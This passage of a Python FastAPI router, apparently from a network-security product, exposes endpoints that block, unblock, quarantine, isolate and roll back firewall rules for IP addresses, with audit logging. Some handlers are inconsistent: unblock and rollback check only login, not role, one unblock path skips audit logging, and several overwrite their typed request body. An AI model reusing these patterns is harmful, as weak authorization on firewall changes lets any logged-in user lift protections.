    return _get_firewall().block_ip(
        ip=body.ip, reason=body.reason or "Threat detected",
        duration_hours=24,
        applied_by=auth_ctx["username"],
    )


@network_router.post("/api/firewall/unblock", summary="Remove firewall block for an IP")
async def firewall_unblock(body: BlockIPRequest, request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.IP_UNBLOCKED,
        detail={"ip": body.ip},
    )
    return _get_firewall().unblock_ip(ip=body.ip, applied_by=auth_ctx["username"])


@network_router.post("/api/firewall/quarantine", summary="Quarantine an IP via firewall rules")
async def firewall_quarantine(body: QuarantineRequest, request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    if auth_ctx["role"] not in ("admin", "superadmin"):
        return JSONResponse({"error": "Admin only"}, status_code=403)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.IP_QUARANTINED,
        detail={"ip": body.ip, "reason": body.reason},
    )
    return _get_firewall().quarantine_ip(
        ip=body.ip, reason=body.reason or "Suspicious activity",
        duration_hours=4,
        applied_by=auth_ctx["username"],
    )


@network_router.get("/api/firewall/rules", summary="Get active firewall rules")
async def firewall_rules(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"rules": _get_firewall().get_active_rules()}


@network_router.get("/api/firewall/audit", summary="Get firewall audit log")
async def firewall_audit(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"log": _get_firewall().get_audit_log(limit=limit)}


@network_router.get("/api/firewall/stats", summary="Get firewall statistics")
async def firewall_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return _get_firewall().get_stats()


@network_router.post("/api/firewall/rollback", summary="Rollback last firewall rule")
async def firewall_rollback(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    # Audit trail: admin action
    audit_logger.log(
        AuditAction.FIREWALL_ROLLBACK,
        detail={},
    )
    return _get_firewall().rollback_last()


@network_router.get("/api/response/firewall-status", summary="Get real OS firewall integration status")
async def response_firewall_status(request: Request):
    """Show whether the system is using real OS firewall commands or dry-run.

    Displays: OS type, firewall tool (netsh/iptables/pf), active rules,
    and whether commands are actually executed or just generated.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.response_engine import response_engine
    return response_engine.get_firewall_status()


@network_router.post("/api/response/enable-firewall", summary="Enable real OS firewall execution")
async def enable_real_firewall(request: Request):
    """Switch from dry-run to real firewall execution.

    When enabled, block_ip/quarantine commands will actually be
    executed against the OS firewall (requires admin privileges).
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden — admin only"}, status_code=403)
    body = await request.json()
    dry_run = body.get("dry_run", True)
    from src.network.response_engine import response_engine
    result = response_engine.enable_real_firewall(dry_run=dry_run)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], auth_ctx["username"],
                     detail={"action": "enable_firewall", "dry_run": dry_run})
    return result


@network_router.post("/api/response/block-ip", summary="Block a specific IP via OS firewall")
async def block_ip_real(request: Request, body: BlockIPRequest):
    """Block an IP address using the real OS firewall.

    Generates and optionally executes:
    - Windows: netsh advfirewall firewall add rule
    - Linux: iptables -A INPUT -s <ip> -j DROP
    - macOS: pf block rules
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    body = await request.json()
    ip = body.get("ip", "")
    reason = body.get("reason", "Manual block by analyst")
    duration = 24
    if not ip:
        return JSONResponse({"error": "ip is required"}, status_code=400)
    from src.network.response_engine import response_engine
    result = response_engine._block_ip(ip)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], auth_ctx["username"],
                     detail={"action": "block_ip", "ip": ip, "reason": reason})
    return result


@network_router.post("/api/response/quarantine-ip", summary="Quarantine a device via OS firewall")
async def quarantine_ip_real(request: Request, body: QuarantineRequest):
    """Quarantine a device — allow only admin subnet access.

    Creates firewall rules that block all traffic to/from the device
    except from the admin management subnet.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    body = await request.json()
    ip = body.get("ip", "")
    if not ip:
        return JSONResponse({"error": "ip is required"}, status_code=400)
    from src.network.response_engine import response_engine
    result = response_engine._quarantine_device(ip)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], auth_ctx["username"],
                     detail={"action": "quarantine_device", "ip": ip})
    return result


@network_router.post("/api/response/isolate-ip", summary="Fully isolate a device from network")
async def isolate_ip_real(request: Request, body: IsolateIPRequest):
    """Fully isolate an endpoint — block all network traffic.

    Uses the OS firewall to drop all inbound and outbound traffic
    for the specified IP address.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    body = await request.json()
    ip = body.get("ip", "")
    if not ip:
        return JSONResponse({"error": "ip is required"}, status_code=400)
    from src.network.response_engine import response_engine
    result = response_engine._isolate_endpoint(ip)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], auth_ctx["username"],
                     detail={"action": "isolate_endpoint", "ip": ip})
    return result


@network_router.post("/api/response/unblock-ip", summary="Remove all firewall blocks for an IP")
async def unblock_ip_real(request: Request):
    """Remove all firewall rules blocking a specific IP."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    body = await request.json()
    ip = body.get("ip", "")
    if not ip:
        return JSONResponse({"error": "ip is required"}, status_code=400)
    from src.network.response_engine import response_engine
    result = response_engine._firewall.unblock_ip(ip, applied_by="analyst") if response_engine._firewall else {"error": "No firewall"}
    response_engine._blocked_ips.pop(ip, None)
    response_engine._quarantined_devices.pop(ip, None)
    response_engine._isolated_endpoints.pop(ip, None)
    return result


@network_router.get("/api/response/firewall-audit", summary="Get OS firewall audit log")
async def response_firewall_audit(request: Request, limit: int = 50):
    """Get the audit trail of all OS firewall commands generated/executed."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.response_engine import response_engine
    return {"audit_log": response_engine.get_firewall_audit_log(limit)}


